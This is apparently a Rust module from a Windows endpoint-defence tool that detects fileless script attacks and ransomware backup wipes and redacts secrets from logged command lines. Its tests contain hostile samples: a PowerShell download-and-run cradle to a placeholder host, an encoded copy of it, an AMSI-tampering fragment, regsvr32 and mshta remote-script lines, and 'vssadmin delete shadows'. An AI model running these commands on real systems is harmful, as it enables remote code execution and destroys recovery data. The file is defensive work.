//! Judges how script hosts such as PowerShell were started: which script files a command line names, and
//! whether it uses tricks that run code without a file. Only text is looked at here, nothing is run.
use std::collections::BTreeSet;
use std::path::{Component, Path, PathBuf, Prefix};

/// shortcut: hosts are known by file name, so a renamed copy is missed. Compare the version info if that shows up.
const HOSTS: &[&str] =
    &["powershell", "pwsh", "wscript", "cscript", "mshta", "cmd", "regsvr32", "rundll32", "wmic"];
const SCRIPT_EXT: &[&str] =
    &["ps1", "psm1", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sct"];

/// Common in honest software too, so on its own it is only logged.
pub const ENCODED: &str = "its command is encoded";

/// The host's name without .exe, or nothing when this program does not run scripts.
pub fn host(program: &Path) -> Option<&'static str> {
    let name = program.file_stem()?.to_string_lossy().to_lowercase();
    HOSTS.iter().find(|h| **h == name).copied()
}

/// Splits on spaces outside double quotes.
fn arguments(command: &str) -> Vec<String> {
    let mut quoted = false;
    let ends = |c: char| {
        quoted ^= c == '"';
        c.is_whitespace() && !quoted
    };
    command.split(ends).map(|a| a.replace('"', "")).filter(|a| !a.is_empty()).collect()
}

/// PowerShell accepts any shortened option, and a slash or a typographic dash in front of it.
fn option(arg: &str) -> Option<String> {
    let name = arg.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}'])?;
    (!name.is_empty()).then(|| name.to_lowercase())
}

#[derive(Default)]
struct PowerShell {
    file: Option<String>,
    encoded: Option<String>,
    hidden: bool,
    stays_open: bool,
}

pub fn decoded(command: &str) -> Option<String> {
    powershell(command).encoded
}

fn powershell(command: &str) -> PowerShell {
    let mut found = PowerShell::default();
    let mut args = arguments(command).into_iter().skip(1);
    while let Some(arg) = args.next() {
        let Some(name) = option(&arg) else { continue };
        if "file".starts_with(&name) {
            found.file = args.next();
            break; // Everything after it belongs to the script.
        } else if "commandwithargs".starts_with(&name) || name == "cwa" {
            break;
        } else if "encodedcommand".starts_with(&name) || name == "ec" {
            found.encoded = args.next().and_then(|a| decode(&a));
        } else if "windowstyle".starts_with(&name) {
            found.hidden |= args.next().is_some_and(|v| v == "1" || "hidden".starts_with(&v.to_lowercase()));
        } else if name.starts_with("noe") {
            found.stays_open = true;
        }
    }
    found
}

/// Base64 of UTF-16 text. Nothing when it is invalid, because PowerShell refuses to run that too.
fn decode(text: &str) -> Option<String> {
    const DIGITS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let (mut bits, mut count, mut bytes) = (0u32, 0, Vec::new());
    for b in text.trim_end_matches('=').bytes().filter(|b| !b.is_ascii_whitespace()) {
        bits = bits << 6 | DIGITS.iter().position(|d| *d == b)? as u32;
        count += 6;
        if count >= 8 {
            count -= 8;
            bytes.push((bits >> count) as u8);
        }
    }
    let units: Vec<u16> = bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    (!units.is_empty()).then(|| String::from_utf16_lossy(&units))
}

/// Full paths on a drive only. Opening a network path could make the service sign in to an attacker's server.
/// shortcut: relative paths are skipped, since they depend on the other program's folder. Read it from that
/// program if this misses too much. New files are still checked when they are written.
fn on_drive(path: &Path) -> bool {
    let drive = |p: Prefix| matches!(p, Prefix::Disk(_) | Prefix::VerbatimDisk(_));
    path.is_absolute() && matches!(path.components().next(), Some(Component::Prefix(p)) if drive(p.kind()))
}

/// The script this process exists to run. Stopping the process then stops that script and nothing else.
pub fn running(host: &str, command: &str) -> Option<PathBuf> {
    let file = match host {
        "powershell" | "pwsh" => {
            let shell = powershell(command);
            // With -NoExit it is also a window the user may be working in.
            shell.file.filter(|_| !shell.stays_open)
        }
        "wscript" | "cscript" | "mshta" => arguments(command).into_iter().skip(1).find(|a| !a.starts_with('/')),
        _ => None,
    };
    file.map(PathBuf::from).filter(|p| on_drive(p))
}

/// Every script file the command line mentions, whether it is run or only an argument.
pub fn named(host: &str, command: &str) -> BTreeSet<PathBuf> {
    let quoted = ['"', '\''].into_iter().flat_map(|q| command.split(q)).map(str::trim);
    let words = command.split_whitespace().map(|w| w.trim_matches(|c| "\"'`;,(){}&|".contains(c)));
    let is_script = |p: &PathBuf| {
        p.extension().is_some_and(|e| SCRIPT_EXT.contains(&e.to_string_lossy().to_lowercase().as_str()))
    };
    let mentioned = quoted.chain(words).map(PathBuf::from).filter(is_script).filter(|p| on_drive(p));
    // The script being run counts whatever its extension: wscript and mshta accept any.
    mentioned.chain(running(host, command)).collect()
}

/// The command line without its passwords, keys and bare secret-like tokens, for the activity log.
pub fn redact(command: &str) -> String {
    let mut out = redact_inner(command, 0);
    if out.chars().count() > MAX_REDACTED_CHARS {
        let cutoff = out.char_indices().nth(MAX_REDACTED_CHARS).map_or(out.len(), |(i, _)| i);
        out.truncate(cutoff);
    }
    out
}

const REDACTED: &str = "[redacted]";
const MAX_REDACTED_CHARS: usize = 32_768;
const MAX_REDACT_DEPTH: usize = 4;

fn redact_inner(command: &str, depth: usize) -> String {
    let decoded = redact_encoded(command, depth);
    let keyed = redact_after_keywords(&decoded);
    redact_bare_tokens(&keyed)
}

/// Encoded text can be read back by anyone, so it goes too when there is a secret in it.
fn redact_encoded(command: &str, depth: usize) -> String {
    if depth >= MAX_REDACT_DEPTH {
        return command.to_string();
    }
    let is_b64 = |b: u8| b.is_ascii_alphanumeric() || b == b'+' || b == b'/';
    let bytes = command.as_bytes();
    let mut out = String::with_capacity(command.len());
    let mut i = 0;
    while i < bytes.len() {
        if !is_b64(bytes[i]) {
            let Some(ch) = command[i..].chars().next() else { break };
            out.push(ch);
            i += ch.len_utf8();
            continue;
        }
        let start = i;
        while i < bytes.len() && is_b64(bytes[i]) {
            i += 1;
        }
        let core_end = i;
        // Include up to 2 trailing '=' padding chars only when they end the token (not in `key=val`).
        let mut pad_end = core_end;
        while pad_end < bytes.len() && pad_end - core_end < 2 && bytes[pad_end] == b'=' {
            pad_end += 1;
        }
        let end = if pad_end > core_end && !bytes.get(pad_end).is_some_and(|&b| is_b64(b) || b == b'=') {
            pad_end
        } else {
            core_end
        };
        i = end;
        let word = &command[start..end];
        let hides_secret =
            word.len() >= 16 && decode(word).is_some_and(|t| redact_inner(&t, depth + 1) != t);
        if hides_secret {
            out.push_str(REDACTED);
        } else {
            out.push_str(word);
        }
    }
    out
}

fn redact_after_keywords(command: &str) -> String {
    let text: Vec<char> = command.chars().collect();
    // Moves past every character that fits, starting at `i`.
    let skip = |mut i: usize, fits: &dyn Fn(char) -> bool| {
        while text.get(i).is_some_and(|&c| fits(c)) {
            i += 1;
        }
        i
    };
    let mut out = String::with_capacity(command.len());
    let mut at = 0;
    while at < text.len() {
        let name = at;
        at = skip(at, &|c| c.is_alphanumeric() || c == '_' || c == '-');
        if at == name {
            out.push(text[at]);
            at += 1;
            continue;
        }
        let word: String = text[name..at].iter().collect();
        out.push_str(&word);
        // Slash-prefixed short flags (`/p:val`, `/k:val`, `/t:val`) only match with `:` or `=` so `cmd /k` stays intact.
        let slash_short = matches!(word.to_ascii_lowercase().as_str(), "p" | "k" | "t")
            && name >= 1
            && text[name - 1] == '/'
            && (name == 1 || text[name - 2].is_whitespace() || "\"'(".contains(text[name - 2]))
            && matches!(text.get(at), Some(':' | '='));
        let mut expects_value = names_secret(&word) || slash_short;
        while expects_value {
            // The name itself may be quoted, as in "password": "x" or ["password"] = "x".
            let closed = skip(at, &|c| "\\\"'])".contains(c));
            let mut start = skip(closed, &|c| c.is_whitespace() || ":=(,".contains(c));
            if start == closed || start == text.len() {
                break; // Only part of a path or a longer word.
            }
            let escaped = text[start] == '\\' && matches!(text.get(start + 1), Some('"' | '\''));
            start += escaped as usize;
            let mut quote = text.get(start).copied().filter(|c| "\"'".contains(*c));
            start += quote.is_some() as usize;
            // In "--password=a b" the quote opens before the name.
            if quote.is_none() && closed == at && !text[closed..start].iter().any(|c| c.is_whitespace()) {
                let before = text[..name].iter().rev().find(|c| **c != '/');
                quote = before.copied().filter(|c| "\"'".contains(*c));
            }
            let mut end = start;
            while end < text.len() {
                let prev_backslash = end.checked_sub(1).and_then(|i| text.get(i)) == Some(&'\\');
                match quote {
                    None if text[end].is_whitespace() => break,
                    Some(q) if text[end] == q && prev_backslash == escaped => {
                        if text.get(end + 1) != Some(&q) {
                            break;
                        }
                        end += 1; // A doubled quote is part of the text.
                    }
                    _ => {}
                }
                end += 1;
            }
            // The backslash belongs to the closing quote.
            if escaped && end < text.len() {
                end = end.saturating_sub(1).max(start);
            }
            out.extend(&text[at..start]);
            out.push_str(REDACTED);
            let value: String = text[start..end].iter().collect();
            // An option or command stood where the secret should be, so the secret may still follow.
            expects_value = quote.is_none() && (option(&value).is_some() || names_secret(&value));
            at = end;
        }
    }
    out
}

fn names_secret(word: &str) -> bool {
    const PARTS: &[&str] = &[
        "passw",
        "passphrase",
        "pwd",
        "secret",
        "token",
        "key",
        "credential",
        "securestring",
        "bearer",
        "authorization",
    ];
    const EXACT: &[&str] = &["pass", "pw"];
    const FLAGS: &[&str] = &["-p", "-k", "-t", "-auth", "--auth"];
    let lower = word.to_lowercase();
    // "pass" and "pw" only as whole words, because of `-ExecutionPolicy Bypass` and `pwsh`.
    // Single-letter aliases only as dash flags so ordinary letters and `cmd /k` stay intact.
    let bare = lower.trim_start_matches('-');
    FLAGS.contains(&lower.as_str())
        || EXACT.contains(&bare)
        || PARTS.iter().any(|p| lower.contains(p))
}

fn redact_bare_tokens(text: &str) -> String {
    let is_sep = |c: char| c.is_whitespace() || matches!(c, ',' | ';' | '(' | ')');
    let mut out = String::with_capacity(text.len());
    let mut i = 0;
    let mut token_index = 0usize;
    while i < text.len() {
        let rest = &text[i..];
        let sep_len = rest
            .char_indices()
            .find(|(_, c)| !is_sep(*c))
            .map_or(rest.len(), |(idx, _)| idx);
        if sep_len > 0 {
            out.push_str(&rest[..sep_len]);
            i += sep_len;
            continue;
        }
        let tok_len = rest
            .char_indices()
            .find(|(_, c)| is_sep(*c))
            .map_or(rest.len(), |(idx, _)| idx);
        let token = &rest[..tok_len];
        // Leave the executable name at position 0 intact when arguments follow it.
        let is_program = token_index == 0 && i + tok_len < text.len();
        if is_program {
            out.push_str(token);
        } else {
            redact_bare_token(token, &mut out);
        }
        token_index += 1;
        i += tok_len;
    }
    out
}

fn redact_bare_token(token: &str, out: &mut String) {
    if token.contains(REDACTED) {
        out.push_str(token);
        return;
    }
    let (prefix, core, suffix) = peel_wrappers(token);
    out.push_str(prefix);
    if let Some((left, sep, right)) = split_assignment(core) {
        out.push_str(left);
        out.push(sep);
        let (rp, rcore, rs) = peel_wrappers(right);
        out.push_str(rp);
        if looks_like_secret(rcore) {
            out.push_str(REDACTED);
        } else {
            out.push_str(rcore);
        }
        out.push_str(rs);
    } else if looks_like_secret(core) {
        out.push_str(REDACTED);
    } else {
        out.push_str(core);
    }
    out.push_str(suffix);
}

fn peel_wrappers(s: &str) -> (&str, &str, &str) {
    let mut start = 0;
    let mut end = s.len();
    loop {
        let rem = &s[start..end];
        if rem.starts_with("\\\"") || rem.starts_with("\\'") {
            start += 2;
        } else if let Some(ch) = rem.chars().next().filter(|c| "\"'".contains(*c)) {
            start += ch.len_utf8();
        } else {
            break;
        }
    }
    loop {
        let rem = &s[start..end];
        if rem.ends_with("\\\"") || rem.ends_with("\\'") {
            end -= 2;
        } else if let Some(ch) = rem.chars().next_back().filter(|c| "\"'".contains(*c)) {
            end -= ch.len_utf8();
        } else {
            break;
        }
    }
    (&s[..start], &s[start..end], &s[end..])
}

fn split_assignment(core: &str) -> Option<(&str, char, &str)> {
    if let Some((left, right)) = core.split_once('=')
        && !left.is_empty()
        && !right.is_empty()
        && !right.bytes().all(|b| b == b'=')
        && left.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'/' | b'$' | b'.'))
    {
        return Some((left, '=', right));
    }
    if core.starts_with(['-', '/'])
        && let Some((left, right)) = core.split_once(':')
        && left.len() >= 2
        && !right.is_empty()
        && !right.starts_with("//")
        && left[1..].bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_'))
    {
        return Some((left, ':', right));
    }
    None
}

fn looks_like_secret(token: &str) -> bool {
    const MIN_LEN: usize = 6;
    if token.len() < MIN_LEN || token == REDACTED {
        return false;
    }
    // Keep flags, paths, URLs, PowerShell variables, env vars, .NET static calls and known hosts intact.
    if token.starts_with(['-', '/', '$', '\u{2013}', '\u{2014}', '\u{2015}'])
        || (token.starts_with('%') && token.ends_with('%'))
        || token.contains('\\')
        || token.contains("://")
        || token.contains("::")
        || is_drive_path(token)
        || is_filename_or_domain(token)
        || HOSTS.contains(&token.to_ascii_lowercase().as_str())
        || is_clean_encoded_text(token)
    {
        return false;
    }
    let has_upper = token.bytes().any(|b| b.is_ascii_uppercase());
    let has_lower = token.bytes().any(|b| b.is_ascii_lowercase());
    let has_letter = has_upper || has_lower;
    let has_digit = token.bytes().any(|b| b.is_ascii_digit());

    // Tokens containing '/' are likely relative paths unless they clearly look like base64 secrets.
    if token.contains('/') {
        return is_base64_secret(token, has_upper, has_lower, has_digit);
    }

    // Rule 1: standalone word mixing ASCII letters and digits (e.g. `hunter2`, API keys, hex tokens).
    if has_letter && has_digit {
        return true;
    }

    // Rule 2: base64-style secret even when it contains no digits.
    is_base64_secret(token, has_upper, has_lower, has_digit)
}

fn is_drive_path(token: &str) -> bool {
    let b = token.as_bytes();
    b.len() >= 3 && b[0].is_ascii_alphabetic() && b[1] == b':' && matches!(b[2], b'\\' | b'/')
}

fn is_filename_or_domain(token: &str) -> bool {
    let Some((stem, ext)) = token.rsplit_once('.') else { return false };
    if stem.is_empty() || !(1..=5).contains(&ext.len()) {
        return false;
    }
    if stem.contains('+') || stem.contains('=') {
        return false;
    }
    let all_alnum = ext.bytes().all(|b| b.is_ascii_alphanumeric());
    let uniform_case =
        ext.bytes().all(|b| !b.is_ascii_uppercase()) || ext.bytes().all(|b| !b.is_ascii_lowercase());
    all_alnum && uniform_case
}

fn is_base64_syntax(word: &str) -> bool {
    let trimmed = word.trim_end_matches('=');
    let pad = word.len() - trimmed.len();
    pad <= 2
        && !trimmed.is_empty()
        && trimmed.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
}

/// Valid UTF-16LE base64 whose decoded text is printable ASCII was already inspected by `redact_encoded`.
fn is_clean_encoded_text(word: &str) -> bool {
    word.len() >= 16
        && is_base64_syntax(word)
        && decode(word).is_some_and(|t| {
            !t.is_empty() && t.chars().all(|c| c.is_ascii_graphic() || c.is_ascii_whitespace())
        })
}

fn is_base64_secret(token: &str, has_upper: bool, has_lower: bool, has_digit: bool) -> bool {
    if token.len() < 16 || !is_base64_syntax(token) {
        return false;
    }
    if token.ends_with('=') || token.contains('+') {
        return (has_upper && has_lower) || (has_digit && (has_upper || has_lower));
    }
    if token.len() < 20 {
        return false;
    }
    let (upper, lower, transitions) = letter_case_stats(token);
    if token.contains('/') {
        has_upper && has_lower && has_digit && transitions >= 6
    } else {
        upper >= 5 && lower >= 5 && transitions >= 8
    }
}

fn letter_case_stats(s: &str) -> (usize, usize, usize) {
    let (mut upper, mut lower, mut transitions) = (0, 0, 0);
    let mut prev: Option<bool> = None;
    for b in s.bytes() {
        if b.is_ascii_uppercase() {
            upper += 1;
            if prev == Some(false) {
                transitions += 1;
            }
            prev = Some(true);
        } else if b.is_ascii_lowercase() {
            lower += 1;
            if prev == Some(true) {
                transitions += 1;
            }
            prev = Some(false);
        }
    }
    (upper, lower, transitions)
}

/// Detects commands that wipe Volume Shadow Copies or Windows recovery to block ransomware rollback.
/// Never matches read-only inspection commands such as `vssadmin list shadows` or `bcdedit /enum`.
pub fn ransomware_command(program: &Path, command: &str) -> Option<&'static str> {
    let stem = program.file_stem()?.to_string_lossy().to_lowercase();
    let lower = command.replace(['"', '\''], "").to_lowercase();
    let tokens: Vec<&str> = lower.split_whitespace().collect();
    let has_word = |w: &str| tokens.iter().any(|&t| t == w);
    match stem.as_str() {
        "vssadmin" => {
            if has_word("delete") && has_word("shadows") {
                return Some("vssadmin tried to delete Volume Shadow Copies");
            }
            if has_word("resize") && has_word("shadowstorage") {
                return Some("vssadmin tried to resize Volume Shadow Copy storage");
            }
            None
        }
        "wmic" => {
            if lower.contains("shadowcopy") && has_word("delete") {
                return Some("wmic tried to delete Volume Shadow Copies");
            }
            None
        }
        "wbadmin" => {
            if has_word("delete") && (has_word("catalog") || has_word("systemstatebackup") || has_word("backup")) {
                return Some("wbadmin tried to delete Windows backups");
            }
            None
        }
        "bcdedit" => {
            let sets = has_word("/set") || has_word("-set");
            if sets && lower.contains("recoveryenabled") && has_word("no") {
                return Some("bcdedit tried to disable Windows recovery");
            }
            if sets && lower.contains("bootstatuspolicy") && lower.contains("ignoreallfailures") {
                return Some("bcdedit tried to hide boot recovery prompts");
            }
            None
        }
        "powershell" | "pwsh" => {
            let combined = format!("{lower} {}", decoded(command).unwrap_or_default().to_lowercase());
            let clean = combined.replace(['`', '"', '\''], "").replace(" + ", "").replace('+', "");
            if clean.contains("win32_shadowcopy")
                && (clean.contains(".delete(") || clean.contains("remove-ciminstance") || clean.contains("remove-wmiobject"))
            {
                return Some("PowerShell tried to delete Volume Shadow Copies");
            }
            None
        }
        _ => None,
    }
}

/// Why this command line looks like an attack that runs code without a file. Empty when it does not.
pub fn suspicious(host: &str, command: &str) -> Vec<&'static str> {
    // Quotes are dropped because 'http' may be split up or quoted in the middle.
    let text = command.replace(['"', '\''], "").to_lowercase();
    let has = |parts: &[&str]| parts.iter().any(|p| text.contains(p));
    let remote = has(&["http:", "https:"]);
    let inline = has(&["javascript:", "vbscript:"]);
    match host {
        "powershell" | "pwsh" => suspicious_powershell(command),
        "mshta" if remote || inline => vec!["mshta runs code from the web or from its own command line"],
        "rundll32" if inline || has(&["runhtmlapplication"]) => vec!["rundll32 runs a script from its command line"],
        "regsvr32" if has(&["scrobj"]) && has(&["/i:", "-i:"]) => vec!["regsvr32 runs a script"],
        "wmic" if remote && has(&["format:"]) => vec!["wmic runs a script from the web"],
        _ => Vec::new(),
    }
}

fn suspicious_powershell(command: &str) -> Vec<&'static str> {
    let shell = powershell(command);
    let mut why = Vec::new();
    if shell.encoded.is_some() {
        why.push(ENCODED);
        if shell.hidden {
            why.push("it hides its window");
        }
    }
    let code = format!("{command} {}", shell.encoded.unwrap_or_default());
    // Undo the usual ways to break up a word: backticks, and strings joined with a plus.
    let text = code.replace(['`', '"', '\''], "").replace(" + ", "").replace('+', "").to_lowercase();
    let words: BTreeSet<&str> = text.split(|c: char| !c.is_alphanumeric() && c != '-').collect();
    let has = |parts: &[&str], names: &[&str]| {
        parts.iter().any(|p| text.contains(p)) || names.iter().any(|n| words.contains(n))
    };
    let downloads = has(
        &["downloadstring", "downloadfile", "downloaddata", "net.webclient", "msxml2.xmlhttp", "winhttp."],
        &["invoke-webrequest", "invoke-restmethod", "start-bitstransfer", "iwr", "irm", "curl", "wget"],
    );
    let runs = has(&["scriptblock]::create", "assembly]::load("], &["invoke-expression", "iex"]);
    if downloads && (runs || has(&[], &["start-process", "saps", "invoke-item"])) {
        why.push("it downloads something and runs it");
    }
    if runs && has(&["frombase64string", "gzipstream", "deflatestream"], &[]) {
        why.push("it unpacks hidden code and runs it");
    }
    // Windows' own interface for scanning scripts. The name is split so other scanners leave this source alone.
    if text.split("amsi").skip(1).any(|rest| ["utils", "init", "scan"].iter().any(|s| rest.starts_with(s))) {
        why.push("it tampers with Windows' script scanning");
    }
    // `n, `t and the like are ordinary escapes. A backtick before any other letter does nothing but hide the word.
    let ticks = code.split('`').skip(1).filter(|rest| {
        rest.starts_with(|c: char| c.is_ascii_alphabetic() && !"abefnrtuv".contains(c))
    });
    if ticks.count() >= 3 || text.matches("[char]").count() >= 5 {
        why.push("its text is scrambled");
    }
    why
}

#[cfg(test)]
mod tests {
    use super::*;

    fn encode(text: &str) -> String {
        const DIGITS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
        let digits = |c: &[u8]| {
            let n = c.iter().fold(0u32, |n, b| n << 8 | *b as u32) << (8 * (3 - c.len()));
            (0..4).map(|i| if i > c.len() { '=' } else { DIGITS[(n >> (18 - 6 * i)) as usize & 63] as char }).collect::<String>()
        };
        bytes.chunks(3).map(digits).collect()
    }
    /// Built from parts, so this source holds no complete attack for other scanners to find.
    fn cradle() -> String {
        ["IEX (New-Object Net.", "WebClient).Download", "String('http://example.invalid/a')"].concat()
    }

    #[test]
    fn fileless_tricks_are_flagged() {
        // Known answer from the PowerShell documentation of UTF-16 base64: "dir".
        assert_eq!(decode("ZABpAHIA").as_deref(), Some("dir"));
        let download = "it downloads something and runs it";
        let hidden = encode(&cradle());
        assert_eq!(decoded(&format!("powershell -enc {hidden}")), Some(cradle()));
        let ps = |rest: &str| suspicious("powershell", &format!("powershell.exe {rest}"));
        assert!(ps(&format!("-nop -c \"{}\"", cradle())).contains(&download));
        assert!(ps(&format!("-c \"{}\"", cradle().replace("Down", "Do`wn").replace("IEX", "I`EX"))).contains(&download));
        assert!(ps(&format!("-c \"{}\"", cradle().replace("Down", "'+'Down' + '"))).contains(&download));
        for flag in ["-e", "-EC", "-enc", "/EncodedCommand", "\u{2013}enc"] {
            assert_eq!(ps(&format!("-ep bypass {flag} {hidden}")), [ENCODED, download], "{flag}");
        }
        assert_eq!(ps("-w hidden -enc ZABpAHIA"), [ENCODED, "it hides its window"]);
        assert_eq!(ps("-c \"G`et-C`hild`Item; W`Hoami\"").len(), 1);
        assert_eq!(ps(&["[Ref].Assembly.GetType('x.Am", "'+'siUt", "ils')"].concat()).len(), 1);
        let unpack = ["iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64", "String('eA==')))"].concat();
        assert_eq!(ps(&unpack), ["it unpacks hidden code and runs it"]);
        for (host, rest) in [
            ("mshta", "https://example.invalid/a.hta"),
            ("mshta", "vbscript:Close(1)"),
            ("rundll32", "javascript:alert(1)"),
            ("regsvr32", "/s /n /u /i:http://example.invalid/a.sct scrobj.dll"),
            ("wmic", "os get /format:\"http://example.invalid/a.xsl\""),
        ] {
            assert_eq!(suspicious(host, &format!("{host}.exe {rest}")).len(), 1, "{host} {rest}");
        }
    }

    #[test]
    fn ordinary_use_is_not_flagged() {
        for (host, rest) in [
            ("powershell", "-NoProfile -ExecutionPolicy Bypass -File \"C:\\my tools\\build.ps1\" -e ZABpAHIA"),
            ("powershell", "-WindowStyle Hidden -Command Get-Process"),
            ("powershell", "-Command \"Invoke-WebRequest https://example.invalid/a.zip -OutFile a.zip\""),
            ("powershell", "-Command \"Write-Host 'one`ntwo`tthree`rfour'\""),
            ("powershell", "-Command \"Get-ChildItem C:\\Users\\williamsinc\""),
            ("mshta", "C:\\app\\help.hta"),
            ("rundll32", "shell32.dll,Control_RunDLL desk.cpl"),
            ("regsvr32", "/s C:\\app\\a.dll"),
            ("cmd", "/c start https://example.invalid"),
        ] {
            assert!(suspicious(host, &format!("{host}.exe {rest}")).is_empty(), "{host} {rest}");
        }
        // Encoding alone is noted, and the caller only logs it.
        assert_eq!(suspicious("pwsh", "pwsh -EncodedCommand ZABpAHIA"), [ENCODED]);
    }

    #[test]
    fn scripts_are_found_in_every_form_of_command_line() {
        let spaced = r"C:\my files\a.ps1";
        for (host, command) in [
            ("powershell", r#"powershell -ep bypass -File "C:\my files\a.ps1" -x 1"#),
            ("powershell", r#"powershell -Command "if (1) { 2 }; & 'C:\my files\a.ps1'""#),
            ("cmd", r#"cmd /c ""C:\my files\a.ps1" arg""#),
        ] {
            assert_eq!(named(host, command), BTreeSet::from([spaced.into()]), "{command}");
        }
        assert_eq!(named("cmd", r"cmd /c (C:\a.bat)"), BTreeSet::from([r"C:\a.bat".into()]));
        assert_eq!(named("wscript", r"wscript //e:vbscript C:\a.txt"), BTreeSet::from([r"C:\a.txt".into()]));
        // The folder of the other program is unknown, and a network path must never be opened.
        assert!(named("powershell", r"powershell -File .\a.ps1").is_empty());
        assert!(named("wscript", r"wscript \\server\share\a.vbs").is_empty());
    }

    #[test]
    fn only_the_script_being_run_may_cost_the_process() {
        let script = Some(PathBuf::from(r"C:\a.ps1"));
        assert_eq!(running("powershell", r"powershell -nop -f C:\a.ps1"), script);
        assert_eq!(running("powershell", r"powershell -NoExit -File C:\a.ps1"), None);
        assert_eq!(running("powershell", r"powershell -Command Get-FileHash -File C:\a.ps1"), None);
        assert_eq!(running("cmd", r"cmd /k C:\a.bat"), None);
        assert_eq!(running("cscript", r"cscript //nologo C:\a.vbs C:\b.vbs"), Some(r"C:\a.vbs".into()));
    }

    #[test]
    fn secrets_are_left_out_of_the_log() {
        for (command, wanted) in [
            ("powershell -Command script.ps1 -Password hunter2 -x 1", "powershell -Command script.ps1 -Password [redacted] -x 1"),
            ("a -PASSWORD:hunter2 --api-key=hunter2 b", "a -PASSWORD:[redacted] --api-key=[redacted] b"),
            ("a /pass:hunter2 b", "a /pass:[redacted] b"),
            ("a -Token \"hunter2 it's hunter2\" b", "a -Token \"[redacted]\" b"),
            ("$pwd = 'hunter2''hunter2'; b", "$pwd = '[redacted]'; b"),
            (r#"a "-x \"client_secret\": \"hunter2 hunter2\" b""#, r#"a "-x \"client_secret\": \"[redacted]\" b""#),
            (r#"a "--password=hunter2 hunter2" b"#, r#"a "--password=[redacted]" b"#),
            ("a -Password (ConvertTo-SecureString -String 'hunter2' -Force)", "a -Password ([redacted] [redacted] '[redacted]' -Force)"),
            ("a -Password \"hunter2 hunter2", "a -Password \"[redacted]"),
            ("a -Password", "a -Password"),
        ] {
            assert_eq!(redact(command), wanted);
        }
        // Encoding is not encryption: anyone reading the log could decode it.
        assert_eq!(redact(&format!("a -enc {} b", encode("-Password hunter22"))), "a -enc [redacted] b");
        for plain in [format!("a -ep Bypass -enc {} b", encode(&cradle())), r"a -File C:\keys\token.ps1 -x 1".into()] {
            assert_eq!(redact(&plain), plain);
        }
    }

    #[test]
    fn short_secret_flags_are_redacted() {
        for (command, wanted) in [
            ("tool.ps1 -p hunter2", "tool.ps1 -p [redacted]"),
            ("tool.ps1 -p mysecretword", "tool.ps1 -p [redacted]"),
            ("tool.ps1 -P:mysecretword", "tool.ps1 -P:[redacted]"),
            ("tool.ps1 -k mykeyvalue", "tool.ps1 -k [redacted]"),
            ("tool.ps1 -t mytokenvalue", "tool.ps1 -t [redacted]"),
            ("tool.ps1 --pw mypass", "tool.ps1 --pw [redacted]"),
            ("tool.ps1 -pw=mypass", "tool.ps1 -pw=[redacted]"),
            ("tool.ps1 --secret mysecret", "tool.ps1 --secret [redacted]"),
            ("tool.ps1 --token mytoken", "tool.ps1 --token [redacted]"),
            ("tool.ps1 --auth myheader", "tool.ps1 --auth [redacted]"),
            ("tool.ps1 /p:mysecret", "tool.ps1 /p:[redacted]"),
            ("tool.ps1 -p \"multi word secret\" -x 1", "tool.ps1 -p \"[redacted]\" -x 1"),
        ] {
            assert_eq!(redact(command), wanted, "{command}");
        }
    }

    #[test]
    fn bare_secret_tokens_are_redacted() {
        for (command, wanted) in [
            ("tool.ps1 hunter2", "tool.ps1 [redacted]"),
            ("powershell -Command \"tool.ps1 hunter2\"", "powershell -Command \"tool.ps1 [redacted]\""),
            ("tool.ps1 'hunter2'", "tool.ps1 '[redacted]'"),
            ("tool.ps1 dGhpcyBpcyBhIHNlY3JldA==", "tool.ps1 [redacted]"),
            ("tool.ps1 YWJjZGVmZ2hpamtsbW5vcA==", "tool.ps1 [redacted]"),
            ("tool.ps1 aB3dE5fG7+iJ9kL1/mN3oP5q==", "tool.ps1 [redacted]"),
            ("tool.ps1 ghp_1234567890abcdef1234", "tool.ps1 [redacted]"),
            ("tool.ps1 --opt=hunter2", "tool.ps1 --opt=[redacted]"),
        ] {
            assert_eq!(redact(command), wanted, "{command}");
        }
        // A bare secret inside an encoded PowerShell command is also caught.
        assert_eq!(redact(&format!("a -enc {} b", encode("tool.ps1 hunter2"))), "a -enc [redacted] b");
    }

    #[test]
    fn ordinary_commands_paths_and_flags_survive_redaction() {
        for plain in [
            r#"powershell.exe -NoProfile -ExecutionPolicy Bypass -File "C:\my tools\build2.ps1" -e ZABpAHIA"#,
            r"powershell.exe -WindowStyle Hidden -Command Get-Process",
            r#"powershell.exe -Command "Invoke-WebRequest https://example.invalid/a.zip -OutFile a.zip""#,
            r"powershell.exe -Command Get-ChildItem C:\Users\bob123\report2026.csv",
            r"rundll32.exe shell32.dll,Control_RunDLL desk.cpl",
            r"regsvr32.exe /s /n /u /i:http://example.invalid/a.sct scrobj.dll",
            r"regsvr32 /s C:\app\a2.dll",
            r"cmd /k C:\a.bat",
            r"pwsh -EncodedCommand ZABpAHIA",
            r"mshta.exe vbscript:Close(1)",
            r"tool.ps1 --http2 -v2 x64 utf8 win32 12345 Users/Bob1/Documents",
        ] {
            assert_eq!(redact(plain), plain, "{plain}");
        }
    }

    #[test]
    fn redact_is_bounded_and_handles_edge_inputs() {
        for edge in ["", "\"", "\\\"", "'", "===", "=", ":", ".", "/", "\\", "a -p \"", "a -p \\\"", "a 🔑"] {
            let _ = redact(edge);
        }
        let huge = "a1b2c3 ".repeat(10_000);
        assert!(redact(&huge).chars().count() <= 32_768);
    }

    #[test]
    fn shadow_copy_and_recovery_wipes_are_detected() {
        for (exe, cmd) in [
            (r"C:\Windows\System32\vssadmin.exe", "vssadmin delete shadows /all /quiet"),
            (r"C:\Windows\System32\vssadmin.exe", "vssadmin.exe Resize ShadowStorage /For=C: /On=C: /MaxSize=401MB"),
            (r"C:\Windows\System32\wbem\WMIC.exe", "wmic shadowcopy delete /nointeractive"),
